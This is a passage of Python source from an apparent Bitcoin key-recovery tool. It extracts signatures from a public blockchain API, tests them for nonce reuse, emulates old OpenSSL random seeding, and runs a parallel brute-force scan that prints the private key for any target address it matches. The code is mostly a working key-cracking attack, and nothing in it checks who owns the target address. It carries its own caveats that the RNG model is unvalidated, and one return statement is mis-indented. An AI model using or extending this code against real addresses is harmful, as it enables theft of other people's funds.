        "states": states,
        "estimated_seconds": round(work_seconds, 1),
        "estimated_years": round(years, 3) if years < 1e6 else None,
        "classification": label,
        "note": note,
        "estimate_basis": (
            f"states x {seconds_per_key:.2e} s/key "
            "(pure-Python ECDSA; a C implementation is roughly 10-100x faster, "
            "which does not change any classification above)"
        ),
        "is_estimate": True,
    }


def diagnose_failure(scan_result: Optional[Dict] = None,
                     evidence: Optional[Dict] = None,
                     checked_states: Optional[int] = None,
                     scope: Optional[Dict] = None) -> Dict[str, Any]:
    """Build the Diagnostic Mode report for a "not found" scan result.

    Reports (a) how many candidates were actually enumerated, and (b) why the
    target did not match, separating what the evidence rules out from what it
    merely cannot reach.

    `evidence` accepts the nonce-reuse / fingerprint blocks emitted by
    `chain_*.json` and `analyze_differential`.
    """
    scan_result = scan_result or {}
    evidence = evidence or {}

    if checked_states is None:
        checked_states = int(
            scan_result.get("iterations")
            or scan_result.get("states")
            or scan_result.get("key_checks")
            or 0)

    found = bool(scan_result.get("found"))
    iterations = int(scan_result.get("iterations") or checked_states or 0)
    elapsed = float(scan_result.get("elapsed_seconds")
                    or scan_result.get("elapsed") or 0.0)

    profile = exact_bounded_profile()
    scoped_states = int((scope or {}).get("states") or profile["states"])

    findings: List[Dict[str, Any]] = []

    nonce = evidence.get("nonce_reuse_check") or evidence.get("nonce") or {}
    if nonce:
        r_match = bool(nonce.get("r_match"))
        recovered = bool(nonce.get("key_recovered"))
        if recovered:
            findings.append({
                "code": "NONCE_REUSE_RECOVERED",
                "letter": "verified",
                "impact": "key_recoverable",
                "summary": "Nonce reuse produced a private key.",
                "detail": str(nonce.get("detail") or ""),
            })
        elif not r_match:
            findings.append({
                "code": "NO_NONCE_REUSE",
                "letter": "verified",
                "impact": "rules_out_lattice_attack",
                "summary": "Signature pair carries no reused nonce.",
                "detail": (
                    "r1 != r2, so the deterministic-nonce and lattice "
                    "(LLL/BKZ) avenues are ruled out by direct observation. "
                    "Widening a keypool scan does not reopen them."
                ),
                "observed": {"r_match": False},
            })

    fp = evidence.get("cross_tx_fingerprint") or evidence.get("fingerprint") or {}
    if fp.get("consistent_pubkey_type"):
        findings.append({
            "code": "KEYSOURCE_ATTRIBUTION",
            "letter": "out_of_scope",
            "impact": "shapes_likelihood",
            "summary": str(fp.get("verdict") or "wallet fingerprint assigned"),
            "detail": (
                "Attribution identifies which software produced the key; it "
                "does not bound the key material itself."
            ),
        })

    if found:
        finding_class = "key_found"
        findings.append({
            "code": "SCAN_MATCH",
            "letter": "verified",
            "impact": "key_recovered",
            "summary": "A candidate matched the target public key.",
            "detail": str(scan_result.get("private_key") or ""),
        })
    else:
        finding_class = "no_key_found"
        findings.extend([
            {
                "code": "KEY_OUTSIDE_SCANNED_KEYPOOL",
                "letter": "inconclusive",
                "impact": "explains_non_match",
                "summary": (
                    "The spending key may simply be outside the enumerated "
                    "keypool range."
                ),
                "detail": (
                    "A non-match only excludes the states that were actually "
                    "enumerated. It is not evidence about the rest of the "
                    "keypool, nor about the wallet."
                ),
            },
            {
                "code": "OS_ENTROPY_UNREACHABLE",
                "letter": "verified",
                "impact": "intractable_by_construction",
                "summary": (
                    "Keys drawn from OS entropy cannot be enumerated."
                ),
                "detail": (
                    "CSPRNG-sourced keys occupy a search space of order "
                    "2^256. No finite time window, PRNG ordering, or entropy "
                    "format makes that space traversable, so widening the "
                    "scan cannot recover them."
                ),
            },
            {
                "code": "RNG_MODEL_UNVALIDATED",
                "letter": "inconclusive",
                "impact": "results_not_transferable",
                "summary": (
                    "The historical RNG emulation is not validated against "
                    "the original OpenSSL build."
                ),
                "detail": (
                    "Candidate states come from a model, not from a verified "
                    "reproduction of the historical generator. Even a "
                    "positive result would require independent confirmation."
                ),
            },
        ])

    # A negative result says nothing about the validity of the crypto or about
    # ownership of the funds; keep that explicit so it cannot be read as a
    # partial finding.
    non_findings = [
        "Does not show the target is unspendable.",
        "Does not show the model is correct - only that no candidate matched.",
        "Does not attribute authorship or ownership of the address.",
        "Does not indicate how close the search came to the key.",
    ]

    report: Dict[str, Any] = {
        "report_type": "diagnostic",
        "schema_version": DIAGNOSTIC_SCHEMA_VERSION,
        "status": "found" if found else "not_found",
        "finding_class": finding_class,
        "scan_coverage": {
            "states_declared": scoped_states,
            "states_enumerated": checked_states,
            "iterations": iterations,
            "elapsed_seconds": round(elapsed, 3),
            "coverage_ratio": (
                round(checked_states / scoped_states, 6)
                if scoped_states else None
            ),
            "window": [
                int((scope or {}).get("start_ts")
                    or profile["timestamp_range"][0]),
                int((scope or {}).get("end_ts")
                    or profile["timestamp_range"][1]),
            ],
            "clock_basis": "model-assumption, not observed",
        },
        "feasibility": _feasibility(scoped_states),
        "findings": findings,
        "summary": {
            "total_findings": len(findings),
            "by_letter": {
                letter: sum(1 for f in findings if f["letter"] == letter)
                for letter, _ in NO_FINDING_LETTERS
            },
        },
        "does_not_imply": non_findings,
        "interpretation_guide": [
            f"{letter}: {text}" for letter, text in NO_FINDING_LETTERS
        ],
        "model_boundaries": [
            "Time window, tick quantization and PID mask are assumptions.",
            "Time-window state counts are not a usable search space.",
            "Additional time depth or PRNG variants do not change the "
            "feasibility classification above.",
        ],
    }
    return report


def render_diagnostic(report: Dict[str, Any]) -> str:
    """Render a Diagnostic Mode report as plain text."""
    cov = report.get("scan_coverage", {})
    feas = report.get("feasibility", {})
    out: List[str] = []
    out.append("=" * 72)
    out.append(" DIAGNOSTIC MODE -- NEGATIVE RESULT ANALYSIS")
    out.append("=" * 72)
    out.append(f" Status          : {str(report.get('status', '')).upper()}")
    out.append(f" Finding class   : {report.get('finding_class', 'n/a')}")
    out.append(f" Schema          : {report.get('schema_version', 'n/a')}")
    out.append("")
    out.append(" COVERAGE")
    out.append(f"   States declared     : {cov.get('states_declared', 0):,}")
    out.append(f"   States enumerated   : {cov.get('states_enumerated', 0):,}")
    ratio = cov.get("coverage_ratio")
    out.append(f"   Coverage ratio      : "
               f"{ratio if ratio is not None else 'n/a'}")
    out.append(f"   Window              : {cov.get('window', ['n/a', 'n/a'])}")
    out.append(f"   Clock basis         : {cov.get('clock_basis', 'n/a')}")
    out.append("")
    out.append(" FEASIBILITY")
    out.append(f"   Classification      : {feas.get('classification', 'n/a')}")
    out.append(f"   Estimated years     : "
               f"{feas.get('estimated_years') if feas.get('estimated_years') is not None else 'n/a'}")
    out.append(f"   Basis               : {feas.get('note', '')}")
    out.append("")
    out.append(" FINDINGS")
    for finding in report.get("findings", []):
        out.append(f"   [{finding['letter']:^14}] {finding['code']}")
        out.append(f"       {finding['summary']}")
        if finding.get("detail"):
            out.append(f"       {finding['detail']}")
    out.append("")
    out.append(" THIS REPORT DOES NOT IMPLY")
    for item in report.get("does_not_imply", []):
        out.append(f"   - {item}")
    out.append("")
    out.append(" MODEL BOUNDARIES")
    for item in report.get("model_boundaries", []):
        out.append(f"   - {item}")
    out.append("=" * 72)
    return "\n".join(out)



# =====================================================================
# FORENSIC THREAD 4: Bitcoin-Qt Keypool Ordering
# =====================================================================
#
# Bitcoin-Qt 0.3.x generates keys in a pool of 100 keys at startup.
# The "Funding Tx" key is NOT key #1; it's key #N (N = keypool index).
# Each key in the pool is generated sequentially, so:
#   key[N] = SHA1(PRNG_state + N)
#
# If we know the wallet creation time (from --chain-date), the first
# key (key #0) was generated at T_wallet. The N-th key was generated
# moments later (within 1-2 seconds of T_wallet).
#
# IMPACT: If the funding tx was made soon after wallet creation,
# we can constrain the timestamp to T_wallet + [0, 5 seconds].
#
# STRICT MODE: With --force-keypool-window, enforce max 300s (5 min)
# from wallet creation to funding tx. No auto-expansion to 4649s.

class KeypoolOrdering:
    """Account for Bitcoin-Qt Keypool key ordering."""

    # Bitcoin-Qt 0.3.x default keypool size
    DEFAULT_KEYPOOL_SIZE = 100

    # Typical delay between wallet creation and first tx
    # (user creates wallet, then sends within seconds to minutes)
    TYPICAL_DELAY_MIN = 0    # seconds after wallet creation
    TYPICAL_DELAY_MAX = 300  # 5 minutes max assumed
    STRICT_MAX_DELAY = 300   # Hard cap for --force-keypool-window

    @staticmethod
    def estimate_key_index(wallet_creation_ts: int, funding_ts: int,
                           max_delay: int = 300, strict: bool = False) -> Dict:
        """
        Estimate which keypool index was used for the funding tx.
        The key was generated at wallet creation, not at funding time.
        
        Args:
            wallet_creation_ts: Unix timestamp of wallet creation
            funding_ts: Unix timestamp of funding transaction
            max_delay: Maximum allowed delay (default 300s)
            strict: If True, enforce strict 300s cap, no pool refill fallback
        """
        delay = funding_ts - wallet_creation_ts

        if delay < 0:
            # Funding before wallet creation = impossible
            return {
                "error": "Funding tx predates wallet creation",
                "delay_seconds": delay,
                "recommendation": "Check chain-date accuracy",
            }

        effective_max = KeypoolOrdering.STRICT_MAX_DELAY if strict else max_delay

        if delay > effective_max:
            if strict:
                # STRICT MODE: Force clamp to max_delay, no pool refill
                return {
                    "keypool_index": None,
                    "delay_seconds": delay,
                    "pool_refill": False,
                    "strict_enforced": True,
                    "note": f"STRICT MODE: Delay {delay}s > {effective_max}s cap. "
                            f"Clamped to {effective_max}s window. No pool refill allowed.",
                    "search_window": (wallet_creation_ts, wallet_creation_ts + effective_max),
                }
            else:
                # Legacy: Long delay = key may have been generated later (pool refill)
                return {
                    "keypool_index": None,
                    "delay_seconds": delay,
                    "pool_refill": True,
                    "note": f"Delay {delay}s > {max_delay}s: pool likely refilled. "
                            f"Search window expanded.",
                    "search_window": (wallet_creation_ts, wallet_creation_ts + max_delay),
                }

        # Key was generated within seconds of wallet creation
        # Estimate keypool index based on key generation speed
        # In 2011, key generation took ~10-50ms per key
        estimated_keys_per_second = 20  # conservative estimate
        estimated_index = min(delay * estimated_keys_per_second,
                             KeypoolOrdering.DEFAULT_KEYPOOL_SIZE - 1)

        return {
            "keypool_index": estimated_index,
            "delay_seconds": delay,
            "pool_refill": False,
            "strict_enforced": strict,
            "estimated_keys_generated": estimated_index + 1,
            "search_window": (wallet_creation_ts, wallet_creation_ts + 5),
            "note": f"Key likely #{estimated_index} in pool. "
                    f"Generated within 5s of wallet creation.",
            "time_constraint": {
                "start": wallet_creation_ts,
                "end": wallet_creation_ts + 5,
                "reduction": f"From {delay}s window to 5s window = {max(1, delay//5)}x reduction",
            },
        }


# =====================================================================
# UNIFIED SPACE COLLAPSE ENGINE
# =====================================================================

class SpaceCollapseEngine:
    """
    Combines all forensic threads to collapse the brute-force search space.

    Before: timestamp * microseconds * PIDs = billions of candidates
    After:  timestamp * 64_ticks * (reduced PIDs) = millions of candidates

    Reduction factors:
      - DER side channel:   2-8 bits (2x-256x)
      - High-S fingerprint: version-specific PID ranges
      - Tick quantization:  15,625x (1M us -> 64 ticks)
      - Keypool ordering:   5s window instead of days
    """

    @staticmethod
    def collapse(
        sigs: List[Dict],
        chain_date: Optional[datetime.date] = None,
        tx_timestamps: Optional[List[int]] = None,
        verbose: bool = True,
        strict_keypool: bool = False,
        threaded: bool = True,
        anchor_timestamp: Optional[int] = None,
        time_window_seconds: int = 3600,
        keypool_max_index: int = 20,
    ) -> Dict:
        """Run all forensic threads and compute collapsed search space (v4.0 Multi-threaded)."""

        if time_window_seconds < 0:
            raise ValueError("time_window_seconds must be non-negative")
        if not 0 <= keypool_max_index < KeypoolOrdering.DEFAULT_KEYPOOL_SIZE:
            raise ValueError("keypool_max_index must be between 0 and 99")

        result = {
            "der_analysis": {},
            "tick_quantization": {},
            "keypool_estimate": {},
            "collapsed_space": {},
            "threaded_estimate": {},
        }

        # Thread 1: DER side channel (with High-S normalization)
        normalized_sigs = []
        for sig in sigs:
            sig_copy = sig.copy()
            s_val = sig_copy.get("s_int", 0)
            if s_val > 0:
                sig_copy["s_int"] = normalize_s(s_val)
                sig_copy["s_normalized"] = s_val != sig_copy["s_int"]
            normalized_sigs.append(sig_copy)
        
        der = DERSideChannel.analyze_k_bitlength(normalized_sigs)
        result["der_analysis"] = der

        # Thread 2: High-S fingerprint
        tx_year = 2011
        if tx_timestamps:
            tx_year = datetime.datetime.fromtimestamp(tx_timestamps[0]).year
        hs = HighSLowSFingerprint.identify_version(normalized_sigs, tx_year)
        result["high_s_fingerprint"] = hs

        # Thread 3: Tick quantization
        if anchor_timestamp is not None:
            start_ts = int(anchor_timestamp) - time_window_seconds
        elif tx_timestamps:
            start_ts = int(tx_timestamps[0]) - time_window_seconds
        elif chain_date:
            dt = datetime.datetime.combine(chain_date, datetime.time())
            start_ts = int(dt.timestamp())
        else:
            start_ts = 1300843049 - time_window_seconds

        end_ts = start_ts + (2 * time_window_seconds)

        # Use Windows PID masked count (769) instead of 5000
        tick = WindowsTickQuantizer.estimate_space_reduction(start_ts, end_ts, WIN_PID_COUNT)
        result["tick_quantization"] = tick

        # Thread 4: Keypool (with strict mode). The index range is an
        # explicit hypothesis and is reported separately from seed states.
        if chain_date and tx_timestamps:
            wallet_ts = int(datetime.datetime.combine(
                chain_date, datetime.time()).timestamp())
            kp = KeypoolOrdering.estimate_key_index(wallet_ts, tx_timestamps[0], strict=strict_keypool)
            result["keypool_estimate"] = kp
            if kp.get("time_constraint") and anchor_timestamp is None:
                tc = kp["time_constraint"]
                start_ts = tc["start"]
                end_ts = tc["end"]

        # Compute collapsed space with Windows PID masking (769 PIDs)
        total_seconds = end_ts - start_ts + 1
        pids_count = WIN_PID_COUNT
        ticks_per_sec = WIN_TICKS_PER_SECOND

        collapsed = total_seconds * ticks_per_sec * pids_count
        naive = total_seconds * 1_000_000 * 5000  # naive uses full PID range
        keypool_checks = keypool_max_index + 1

        result["collapsed_space"] = {
            "start_ts": start_ts,
            "end_ts": end_ts,
            "total_seconds": total_seconds,
            "naive_space": naive,
            "collapsed_space": collapsed,
            "reduction_factor": round(naive / max(collapsed, 1), 1),
            "is_feasible": collapsed < 500_000_000,  # <500M = tractable
            "pids_used": pids_count,
            "pid_mask": f"PID % 4 == 0 in [{WIN_PID_MIN}..{WIN_PID_MAX}]",
            "anchor_timestamp": start_ts + time_window_seconds,
            "time_window_seconds": time_window_seconds,
            "time_window": f"+/-{time_window_seconds}s",
            "keypool_index_range": [0, keypool_max_index],
            "keypool_checks_per_seed": keypool_checks,
            "key_checks": collapsed * keypool_checks,
            "execution_status": "bounds-only; no scan executed",
        }

        if verbose:
            print(f"\n{'='*60}")
            print(f"  FORENSIC SPACE COLLAPSE ANALYSIS (v4.0)")
            print(f"{'='*60}")
            print(f"\n  Thread 1: DER Side Channel")
            for c in der.get("constraints", [])[:3]:
                print(f"    {c['txid'][:16]}...: r={c['r_byte_len']}B, "
                      f"k_max={c['k_max_bits']}bits, "
                      f"reduction=2^{c['bits_constrained']}")
            print(f"\n  Thread 2: High-S Fingerprint & Normalization")
            print(f"    {hs.get('diagnosis', 'N/A')}")
            norm_count = sum(1 for s in normalized_sigs if s.get('s_normalized'))
            if norm_count > 0:
                print(f"    High-S normalized: {norm_count} signature(s)")
            print(f"\n  Thread 3: Windows Tick Quantization")
            print(f"    Naive:    {tick['naive_space_microseconds']:,} candidates")
            print(f"    Quantized:{tick['quantized_space_ticks']:,} candidates")
            print(f"    Reduction:{tick['reduction_factor']}x")
            print(f"\n  Thread 4: Keypool Ordering")
            kp = result["keypool_estimate"]
            if kp.get("time_constraint"):
                tc = kp["time_constraint"]
                print(f"    Window:   {tc['start']} - {tc['end']} (5 seconds)")
                print(f"    Reduction:{tc['reduction']}")
                if kp.get("strict_enforced"):
                    print(f"    STRICT MODE ENFORCED: 300s cap, no pool refill")
            elif kp.get("error"):
                print(f"    {kp['error']}")
            print(f"\n  COLLAPSED SPACE (Single-threaded):")
            print(f"    Before: {naive:>20,} candidates (full PID range)")
            print(f"    After:  {collapsed:>20,} candidates (PIDs={pids_count}, 64 ticks/s)")
            print(f"    Factor: {naive//max(collapsed,1):>20,}x reduction")
            print(f"    Feasible: {'YES' if collapsed < 500_000_000 else 'NO (still too large)'}")
            print(f"\n  KEYPOOL HYPOTHESIS: indices 0..{keypool_max_index}")
            print(f"    Seed states: {collapsed:,}")
            print(f"    Key checks:  {collapsed * keypool_checks:,}")
            print("    Execution:   bounds-only; no scan executed")
            print(f"{'='*60}")

        return result


# =====================================================================
# ENGINE 4: Multi-Thread Search Space
# =====================================================================

# Shared counter for progress reporting
_counter = None
_counter_lock = None
_total_candidates = None

def _init_worker(counter, lock, total):
    global _counter, _counter_lock, _total_candidates
    _counter = counter
    _counter_lock = lock
    _total_candidates = total


def _search_chunk(args):
    """Worker: scan quantized states and require an exact SEC1 pubkey match."""
    pid, tid, ts_start, ts_end, target_pubkey, keypool_max_index = args
    global _counter, _counter_lock, _total_candidates

    SECP256k1_curve = ecdsa.SECP256k1
    ORDER_VAL = SECP256k1_curve.order
    local_iters = 0
    ec_errors = 0
    first_ec_error = ""

    for ts in range(ts_start, ts_end + 1):
        # Quantized: only 64 tick-aligned positions per second (15.625ms each)
        for tick_idx in range(WIN_TICKS_PER_SECOND):
            us = tick_idx * WIN_TICK_US
            ms = us // 1000

            # OpenSSL 0.9.8 seed emulation with quantized time. Each seed
            # produces the explicitly bounded keypool indices in one pass.
            eng = OpenSSLEngine()
            eng.seed(ts, pid, tid, ms)
            for keypool_index in range(keypool_max_index + 1):
                local_iters += 1
                d, _ = eng.generate_key()
                if d == 0:
                    continue

                try:
                    point = ecdsa.SigningKey.from_secret_exponent(
                        d, curve=SECP256k1_curve).verifying_key.to_string()
                    if len(target_pubkey) == 65:
                        pubkey = b'\x04' + point
                    else:
                        prefix = b'\x03' if (point[-1] & 1) else b'\x02'
                        pubkey = prefix + point[:32]
                except Exception as exc:
                    ec_errors += 1
                    if not first_ec_error:
                        first_ec_error = str(exc)
                    continue

                if pubkey == target_pubkey:
                    with _counter_lock:
                        _counter.value += local_iters
                    return {
                        "found": True, "timestamp": ts, "pid": pid, "tid": tid,
                        "milliseconds": ms, "keypool_index": keypool_index,
                        "private_key": hex(d)[2:].zfill(64),
                        "public_key": pubkey.hex(), "iterations": local_iters,
                    }

    with _counter_lock:
        _counter.value += local_iters

        return {"found": False, "iterations": local_iters, "ec_errors": ec_errors,
            "first_ec_error": first_ec_error}


def _print_scan_progress(done: int, total: int, elapsed: float) -> None:
    """Render a live single-line scan progress readout in the terminal."""
    pct = done / max(total, 1)
    rps = done / max(elapsed, 0.001)
    eta = elapsed / max(done, 1) * max(total - done, 0)
    line = (f"\r    [{pct*100:6.2f}%] {done:>13,}/{total:,} states  "
            f"{rps:>10,.0f} states/s  {elapsed:>6.1f}s  ETA {eta/60:>6.1f}m")
    sys.stdout.write(line)
    sys.stdout.flush()


class SearchSpaceEngine:
    """
    Engine 4: Parallel brute-force across (timestamp, PID, TID, ms) space.
    """

    def __init__(self, workers: Optional[int] = None):
        self.workers = workers or max(1, cpu_count() - 1)

    def scan(
        self,
        target_pubkey: bytes,
        start_ts: int,
        end_ts: int,
        pids: Optional[List[int]] = None,
        tids: Optional[List[int]] = None,
        verbose: bool = True,
        use_windows_pid_mask: bool = True,
        keypool_max_index: int = 20,
        progress_callback: Optional[Any] = None,
    ) -> Dict:
        if not HAS_ECDSA:
            raise RuntimeError("ecdsa library required")
        if len(target_pubkey) not in (33, 65):
            raise ValueError("exact target public key must be 33 or 65 bytes")
        if len(target_pubkey) == 65 and target_pubkey[0] != 0x04:
            raise ValueError("uncompressed target public key must start with 04")
        if len(target_pubkey) == 33 and target_pubkey[0] not in (0x02, 0x03):
            raise ValueError("compressed target public key must start with 02 or 03")
        if not 0 <= keypool_max_index < KeypoolOrdering.DEFAULT_KEYPOOL_SIZE:
            raise ValueError("keypool_max_index must be between 0 and 99")

        if pids is None:
            if use_windows_pid_mask:
                pids = get_windows_pid_candidates()  # PID % 4 == 0 in [1024..4096]
            else:
                pids = list(range(4, 10001, 2))  # Win32 tight range (legacy)
        if tids is None:
            tids = [0]  # no TID = simpler search

        # Enforce the historical PID restriction even when callers provide a
        # custom list; callers can still provide a narrower subset.
        if use_windows_pid_mask:
            pids = [pid for pid in pids if WIN_PID_MIN <= pid <= WIN_PID_MAX and pid % WIN_PID_STEP == 0]

        total_seconds = end_ts - start_ts + 1
        seed_space = total_seconds * WIN_TICKS_PER_SECOND * len(pids) * len(tids)
        total_space = seed_space * (keypool_max_index + 1)

        if verbose:
            naive = total_seconds * 1_000_000 * len(pids) * len(tids)
            print(f"[*] Engine 4: Multi-Thread Search Space (Tick-Quantized)")
            print(f"    Target:     {target_pubkey.hex()} ({len(target_pubkey)} bytes, exact match)")
            print(f"    Time range: {start_ts} - {end_ts} ({total_seconds:,} seconds)")
            print(f"    PIDs:       {len(pids)} candidates")
            print(f"    TIDs:       {len(tids)} candidates")
            print(f"    Ticks/sec:  {WIN_TICKS_PER_SECOND} (15.625ms quantized)")
            print(f"    Workers:    {self.workers}")
            print(f"    Seed states: {seed_space:,}")
            print(f"    Keypool:    0..{keypool_max_index}")
            print(f"    Key checks:  {total_space:,}")
            print(f"    Naive:      {naive:,} candidates")
            print(f"    Reduction:  {naive // max(total_space, 1):,}x")
            if start_ts == EXACT_START_TS and end_ts == EXACT_END_TS:
                print(f"    Exact bound: <= 12M states; HNP candidate scan ACTIVE")
            print()

        # Build tasks
        chunk_sec = max(1, total_seconds // (self.workers * 4))
        tasks = []
        for pid in pids:
            for tid in tids:
                for ts_start in range(start_ts, end_ts + 1, chunk_sec):
                    ts_end = min(ts_start + chunk_sec - 1, end_ts)
                    tasks.append((pid, tid, ts_start, ts_end, target_pubkey, keypool_max_index))

        if verbose:
            print(f"    Tasks:      {len(tasks)} chunks")
            print()

        t0 = time.time()
        counter = Value('q', 0)
        lock = Lock()

        with Pool(
            processes=self.workers,
            initializer=_init_worker,
            initargs=(counter, lock, total_space),
        ) as pool:
            found = None
            worker_ec_errors = 0
            first_ec_error = ""
            last_progress_report = time.time()
            for result in pool.imap_unordered(_search_chunk, tasks):
                worker_ec_errors += result.get("ec_errors", 0)
                if not first_ec_error:
                    first_ec_error = result.get("first_ec_error", "")
                if result.get("found"):
                    pool.terminate()
                    found = result
                    break
                now = time.time()
                if now - last_progress_report >= 0.4:
                    done = counter.value
                    if progress_callback is not None:
                        progress_callback(done, total_space, now - t0)
                    if verbose:
                        _print_scan_progress(done, total_space, now - t0)
                    last_progress_report = now

        elapsed = time.time() - t0
        if progress_callback is not None:
            progress_callback(counter.value, total_space, elapsed)
        if verbose:
            sys.stdout.write("\n")
            sys.stdout.flush()

        if found:
            found["elapsed_seconds"] = elapsed
            found["total_iterations"] = counter.value
            found["match_mode"] = "exact-public-key"
            if verbose:
                print(f"\n{'='*60}")
                print(f"  KEY FOUND!")
                print(f"{'='*60}")
                print(f"  Timestamp:    {found['timestamp']}")
                print(f"  PID:          {found['pid']}")
                print(f"  TID:          {found['tid']}")
                print(f"  Milliseconds: {found['milliseconds']}")
                print(f"  Private Key:  {found['private_key']}")
                print(f"  Public Key:   {found['public_key'][:48]}...")
                print(f"  Iterations:   {counter.value:,}")
                print(f"  Time:         {elapsed:.2f}s")
                print(f"  Speed:        {counter.value/max(elapsed,0.001):,.0f} keys/s")
                print(f"{'='*60}")
            return found

        if verbose:
            print(f"\n[-] No match. {counter.value:,} iterations, {elapsed:.2f}s")
            print(f"    Speed: {counter.value/max(elapsed,0.001):,.0f} keys/s")
        return {"found": False, "iterations": counter.value, "elapsed_seconds": elapsed,
            "ec_errors": worker_ec_errors, "first_ec_error": first_ec_error,
            "match_mode": "exact-public-key"}


# =====================================================================
# UNIFIED PIPELINE
# =====================================================================

class ForensicsPipeline:
    """
    Orchestrates all 4 engines:
      1. Extract signatures from blockchain
      2. Analyze for k-reuse / LLL / bias
      3. Emulate OpenSSL 0.9.8 state
      4. Brute-force search space
    """

    def __init__(self, api_url: str = "https://mempool.space/api", workers: Optional[int] = None):
        self.extractor = BlockchainExtractor(api_url)
        self.lattice = LatticeAnalyzer()
        self.ssl_engine = OpenSSLEngine()
        self.search_engine = SearchSpaceEngine(workers)

    def run_direct(self, r1: Any, s1: Any, r2: Any = None, s2: Any = None,
                   pubkey: str = "", timestamp: Any = None) -> Dict[str, Any]:
        """Run the deterministic direct-input path without any API calls."""
        report = SignatureSanitizer.direct_report(r1, s1, r2, s2, pubkey, timestamp)
        report["engine2_analysis"] = {
            "nonce_reuse_findings": [],
            "bias_analysis": LatticeAnalyzer.analyze_nonce_bias(report["signatures"]),
        }
        report["engine4_space_collapse"] = {
            "collapsed_space": {"remaining_cases": 1, "deterministic": True}
        }
        return report

    def run_exact_bounded_scan(
        self,
        target_pubkey_hex: str,
        verbose: bool = True,
        progress_callback: Optional[Any] = None,
    ) -> Dict:
        """Run the v4.1 exact-bounded HNP candidate scan immediately.

        The deterministic scan window is LOCKED to [EXACT_START_TS..EXACT_END_TS]
        (+/-120s around the funding anchor), quantized at 64 ticks/sec, and
        constrained to the masked Windows PID pool (769 PIDs) with a single
        keypool index -> 11,861,056 states only.
        """
        clean = str(target_pubkey_hex).strip().replace("0x", "")
        raw = bytes.fromhex(clean)
        if len(raw) not in (33, 65):
            raise ValueError("target public key must be 33 or 65 bytes")
        return self.search_engine.scan(
            target_pubkey=raw,
            start_ts=EXACT_START_TS,
            end_ts=EXACT_END_TS,
            pids=get_windows_pid_candidates(),
            tids=[0],
            verbose=verbose,
            use_windows_pid_mask=True,
            keypool_max_index=0,
            progress_callback=progress_callback,
        )

    @staticmethod
    def analyze_differential(first: Dict[str, Any], second: Dict[str, Any],
                             delta: Optional[int] = None) -> Dict[str, Any]:
        """Analyze extracted (r, s, z) pairs without falling back to brute force."""
        clean_first = SignatureSanitizer.signature(first.get("r"), first.get("s"), first.get("z"))
        clean_second = SignatureSanitizer.signature(second.get("r"), second.get("s"), second.get("z"))
        return analyze_pair(clean_first, clean_second, delta)

    def run(self, txids: List[str], chain_date: Optional[datetime.date] = None,
            strict_keypool: bool = False, use_windows_pid_mask: bool = True,
            anchor_timestamp: Optional[int] = None,
            time_window_seconds: int = 3600,
            keypool_max_index: int = 20,
            kali_boost: bool = False,
            kali_timeout: float = 600.0,
            kali_keyspace: Optional[str] = None,
            kali_bits: int = 110) -> Dict:
        """Run full 4-engine pipeline."""
        result = {
            "txids": txids,
            "chain_date": str(chain_date) if chain_date else None,
            "engine1_signatures": [],
            "engine2_analysis": {},
            "engine3_emulation": {},
            "engine4_space_collapse": {},
            "engine5_search": {},
        }

        # ---- ENGINE 1: Extract ----
        print("=" * 60)
        print("  ENGINE 1: BLOCKCHAIN LIVE EXTRACTOR")
        print("=" * 60)
        sigs = self.extractor.extract_all_signatures(txids)
        result["engine1_signatures"] = sigs
        print(f"\n  Total inputs extracted: {len(sigs)}")
        print(f"  With DER signatures:   {sum(1 for s in sigs if s.get('r'))}")
        print()

        # ---- ENGINE 2: Analyze ----
        print("=" * 60)
        print("  ENGINE 2: SIGNATURE LATTICE & ECDSA")
        print("=" * 60)
        nonce_findings = self.lattice.check_nonce_reuse(sigs)
        bias_analysis = self.lattice.analyze_nonce_bias(sigs)
        result["engine2_analysis"] = {
            "nonce_reuse_findings": nonce_findings,
            "bias_analysis": bias_analysis,
        }
        print(f"  Nonce reuse findings: {len(nonce_findings)}")
        for f in nonce_findings:
            print(f"    [{f['severity']}] {f['detail']}")
        print(f"  Bias: {bias_analysis.get('diagnosis', 'N/A')}")
        print()

        # ---- ENGINE 3: Emulate ----
        print("=" * 60)
        print("  ENGINE 3: OPENSSL 0.9.8 STATE EMULATOR")
        print("=" * 60)
        if chain_date:
            # Estimate search window from chain date
            dt = datetime.datetime.combine(chain_date, datetime.time())
            start_ts = int(dt.timestamp())
            end_ts = start_ts + 86400 * 3  # 3 days
            print(f"  Estimated time window: {start_ts} - {end_ts}")
            print(f"  ({chain_date} to +3 days)")
        else:
            # Try to infer from first signature timestamp
            ts_vals = [s["timestamp"] for s in sigs if s.get("timestamp")]
            if ts_vals:
                start_ts = min(ts_vals) - 86400
                end_ts = max(ts_vals) + 86400
                print(f"  Inferred time window from signatures: {start_ts} - {end_ts}")
            else:
                start_ts = 1300579200  # 2011-03-20
                end_ts = 1300843049   # 2011-03-23
                print(f"  Default time window: {start_ts} - {end_ts}")

        result["engine3_emulation"] = {
            "start_ts": start_ts,
            "end_ts": end_ts,
            "total_seconds": end_ts - start_ts + 1,
        }
        print()

        # ---- ENGINE 4: Space Collapse Analysis ----
        print("=" * 60)
        print("  ENGINE 4: FORENSIC SPACE COLLAPSE")
        print("=" * 60)

        collapse_result = SpaceCollapseEngine.collapse(
            sigs=sigs,
            chain_date=chain_date,
            tx_timestamps=[s["timestamp"] for s in sigs if s.get("timestamp")],
            verbose=True,
            strict_keypool=strict_keypool,
            anchor_timestamp=anchor_timestamp,
            time_window_seconds=time_window_seconds,
            keypool_max_index=keypool_max_index,
        )
        result["engine4_space_collapse"] = collapse_result

        # Update search window based on collapsed space
        cs = collapse_result.get("collapsed_space", {})
        if cs.get("start_ts") and cs.get("end_ts"):
            start_ts = cs["start_ts"]
            end_ts = cs["end_ts"]
            print(f"\n  Collapsed window: {start_ts} - {end_ts} ({cs['total_seconds']:,} seconds)")

        print()

        # ---- ENGINE 5: Search (Tick-Quantized) ----
        print("=" * 60)
        print("  ENGINE 5: MULTI-THREAD SEARCH (TICK-QUANTIZED)")
        print("=" * 60)

        # Determine target pubkey prefix
        target_pubkey = None
        for s in sigs:
            pk = s.get("pubkey_hex", "")
            if pk and len(pk) in (66, 130):
                target_pubkey = bytes.fromhex(pk)
                print(f"  Using exact pubkey: {pk}")
                break

        if target_pubkey:
            search_result = self.search_engine.scan(
                target_pubkey, start_ts, end_ts, verbose=True,
                use_windows_pid_mask=use_windows_pid_mask,
                keypool_max_index=keypool_max_index)

            # ---- ENGINE 5b: KALI NATIVE GPU BOOST ----
            if kali_boost:
                search_result["kali_boost"] = self._kali_boost(
                    target_pubkey, kali_timeout,
